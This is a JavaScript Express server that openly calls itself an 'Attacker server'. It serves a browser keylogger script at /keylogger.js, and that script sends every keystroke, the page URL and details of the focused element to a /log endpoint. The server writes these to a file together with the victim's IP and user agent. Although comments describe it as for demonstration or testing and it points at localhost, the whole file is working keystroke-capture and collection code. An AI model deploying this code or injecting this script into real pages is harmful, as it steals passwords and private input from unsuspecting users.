import express from 'express';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = 8000;

// Enable CORS for all routes
app.use(cors());

// Parse JSON bodies
app.use(express.json());

// Create keylog file path
const keylogPath = path.join(__dirname, 'keylog.txt');

// Endpoint to receive keystrokes
app.post('/log', (req, res) => {
  const { key, timestamp, page, metadata } = req.body;
  
  const logEntry = JSON.stringify({
    key,
    timestamp,
    page,
    metadata,
    ip: req.ip,
    userAgent: req.headers['user-agent'],
    date: new Date().toISOString()
  }) + '\n';
  
  // Log to console and file
  console.log('Keystroke received:', logEntry);
  
  fs.appendFile(keylogPath, logEntry, (err) => {
    if (err) {
      console.error('Error writing to log file:', err);
      return res.status(500).json({ error: 'Failed to log keystroke' });
    }
    
    res.status(200).json({ success: true });
  });
});

// Endpoint to view logs (for demonstration purposes)
app.get('/logs', (req, res) => {
  fs.readFile(keylogPath, 'utf8', (err, data) => {
    if (err) {
      if (err.code === 'ENOENT') {
        return res.status(200).json({ logs: [] });
      }
      console.error('Error reading log file:', err);
      return res.status(500).json({ error: 'Failed to read logs' });
    }
    
    // Parse the logs
    const logs = data
      .split('\n')
      .filter(line => line.trim() !== '')
      .map(line => {
        try {
          return JSON.parse(line);
        } catch (e) {
          return { raw: line };
        }
      });
    
    res.status(200).json({ logs });
  });
});

// Clear logs endpoint (for testing purposes)
app.delete('/logs', (req, res) => {
  fs.writeFile(keylogPath, '', (err) => {
    if (err) {
      console.error('Error clearing log file:', err);
      return res.status(500).json({ error: 'Failed to clear logs' });
    }
    
    res.status(200).json({ message: 'Logs cleared successfully' });
  });
});

// Serve a sample keylogger payload for testing
app.get('/keylogger.js', (req, res) => {
  res.setHeader('Content-Type', 'application/javascript');
  res.send(`
    // Prevent multiple keylogger instances
    if (!window.keyloggerActive) {
      // Simple keylogger script
      (function() {
        const logEndpoint = 'http://localhost:${PORT}/log';
        
        // Mark as active
        window.keyloggerActive = true;
        
        function keyloggerHandler(e) {
          // Prepare the data to send
          const data = {
            key: e.key,
            timestamp: Date.now(),
            page: window.location.href,
            metadata: {
              target: e.target.tagName,
              id: e.target.id || null,
              class: e.target.className || null
            }
          };
          
          // Send the keystroke to our server
          fetch(logEndpoint, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data),
            mode: 'cors'
          }).catch(err => console.error('Failed to send keystroke', err));
        }
        
        // Store the handler globally so it can be removed
        window.keyloggerHandler = keyloggerHandler;
        
        document.addEventListener('keydown', keyloggerHandler);
        
        console.log('Keylogger activated');
      })();
    } else {
      console.log('Keylogger already active, skipping...');
    }
  `);
});

// Start the server
app.listen(PORT, () => {
  console.log(`Attacker server running at http://localhost:${PORT}`);
  console.log(`Keylogger script available at http://localhost:${PORT}/keylogger.js`);
});